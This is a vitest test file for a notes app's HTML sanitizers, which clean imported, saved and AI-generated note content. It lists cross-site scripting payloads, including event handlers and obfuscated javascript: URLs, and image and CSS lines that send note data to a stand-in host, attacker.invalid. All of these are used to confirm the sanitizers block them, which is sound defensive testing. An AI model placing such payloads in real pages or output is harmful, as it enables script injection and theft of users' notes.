import { marked } from 'marked';
import { describe, expect, it } from 'vitest';
import { containsCode, sanitizeAiHtml, sanitizeUntrustedHtml } from '../../src/services/htmlSanitizer';
import { renderMarkdownWithLatex } from '../../src/services/richText';
import { installLlmModule } from '../../src/modules/llm';
import { installNotesModule } from '../../src/modules/notes';
import { installOverlayModule } from '../../src/modules/overlay';
import { installUtilsModule } from '../../src/modules/utils';

const HARMFUL = [
  '<img src="x" onerror="attack()">',
  '<svg onload="attack()"></svg>',
  '<svg><a xlink:href="javascript:attack()"><text>x</text></a></svg>',
  '<svg><a><animate attributeName="href" to="javascript:attack()"></animate></a></svg>',
  '<a href="java&#9;script:attack()">x</a>',
  '<a href="java\nscript:attack()">x</a>',
  '<a href="&#1;javascript:attack()">x</a>',
  '<iframe srcdoc="<script>attack()</script>"></iframe>',
  '<section><img src="x" onerror="attack()"></section>',
  '<form action="https://attacker.invalid"><button formaction="javascript:attack()">x</button></form>',
  '<span data-on-click="[[&quot;attack()&quot;]]">x</span>',
];

describe('HTML that the app did not write', () => {
  window.marked = marked;
  installUtilsModule();
  installNotesModule();
  installOverlayModule();
  installLlmModule();

  it.each(HARMFUL)('cannot run code: %s', async (html) => {
    const note = window.parseNoteHTML(
      `<html><body><section id="note-summary">${html}</section><main>${html}</main></body></html>`,
    );
    const results = {
      filter: sanitizeUntrustedHtml(html),
      'note text': note.mainHTML,
      'note summary': note.summary,
      'note shown on screen': await window.resolveNoteImages(html),
      'note before saving': window.sanitizeHtmlContent(html),
      'AI answer': renderMarkdownWithLatex(html),
      'AI text for a note': window.sanitizeLLMHTML(html),
    };
    for (const [name, result] of Object.entries(results)) {
      expect(result, name).not.toMatch(/attack\(|<iframe|<form|data-on-/);
    }
  });

  it('keeps what notes are made of', () => {
    const html =
      '<h2>Plan</h2><p style="color: red">Text <mark>marked</mark> <a href="https://example.com">link</a></p>' +
      '<ul><li><input type="checkbox" checked="">done</li></ul>' +
      '<span class="note-todo" data-todo-id="t1" contenteditable="false">Task</span>' +
      '<img src="notes/_assets/a.png" data-asset-path="notes/_assets/a.png"><img src="https://example.com/a.png">';
    expect(sanitizeUntrustedHtml(html)).toBe(html);
  });
});

describe('Internet pictures in AI answers', () => {
  const load = (html) =>
    [...new DOMParser().parseFromString(html, 'text/html').querySelectorAll('img, image, video, source')].map(
      (el) => el.getAttribute('src') || el.getAttribute('href') || el.getAttribute('poster') || '',
    );

  it.each([
    '<img src="https://attacker.invalid/?note=secret">',
    '<img src="//attacker.invalid/?note=secret">',
    '<img src="/\\attacker.invalid/?note=secret">',
    '<img srcset="https://attacker.invalid/?note=secret 1x">',
    '<svg><image href="https://attacker.invalid/?note=secret"></image></svg>',
    '<video poster="https://attacker.invalid/?note=secret"></video>',
  ])('are not loaded: %s', (html) => {
    expect(load(sanitizeAiHtml(html)).join()).not.toContain('attacker.invalid');
  });

  it('are not loaded from a style', () => {
    expect(sanitizeAiHtml('<p style="background: url(https://attacker.invalid/a)">x</p>')).toBe('<p>x</p>');
    expect(sanitizeAiHtml('<p style="background: \\75 rl(https://attacker.invalid/a)">x</p>')).toBe('<p>x</p>');
  });

  it('become a link that the user can open', () => {
    expect(sanitizeAiHtml('<img src="https://example.com/a.png" alt="Chart">')).toBe(
      '<a href="https://example.com/a.png" target="_blank" rel="noopener noreferrer">Chart</a>',
    );
  });

  it('stay in the note if they were there before the AI rewrote it', () => {
    const mine = '<img src="https://example.com/mine.png">';
    const result = sanitizeAiHtml(`${mine}<img src="https://attacker.invalid/x">`, `<p>${mine}</p>`);
    expect(load(result)).toEqual(['https://example.com/mine.png']);
  });

  it('leaves the pictures stored with the note', () => {
    const html = '<img src="notes/_assets/a.png"><img src="data:image/png;base64,AA">';
    expect(sanitizeAiHtml(html)).toBe(html);
  });
});

describe('The notice about code in a note', () => {
  it.each([
    '<script>attack()</script>',
    '<img src="x" onerror="attack()">',
    '<a href="java&#9;script:attack()">x</a>',
    '<a href="javascript&colon;attack()">x</a>',
    '<iframe srcdoc="x"></iframe>',
    '<svg><a xlink:href="javascript:attack()"><text>x</text></a></svg>',
    '<b onclick="openNestedNote(\'a\'); attack()">x</b>',
  ])('appears for %s', (html) => {
    expect(containsCode(`<html><body><main><p>Text</p>${html}</main></body></html>`)).toBe(true);
  });

  it.each([
    '<p>Use &lt;script&gt; and onclick="x" or javascript: in a text</p>',
    '<pre><code>element.onclick = () => {};</code></pre>',
    '<a href="https://a.example/?on=1">x</a><img src="data:image/png;base64,AA" alt="a">',
    '<span onclick="openNestedNote(\'notes/a.html\')">Written by an old version of the app</span>',
    '<button onclick="event.stopPropagation(); event.preventDefault(); window.acceptInlineProposal(this)">x</button>',
  ])('stays away for %s', (html) => {
    expect(containsCode(`<html><body><main>${html}</main></body></html>`)).toBe(false);
  });
});
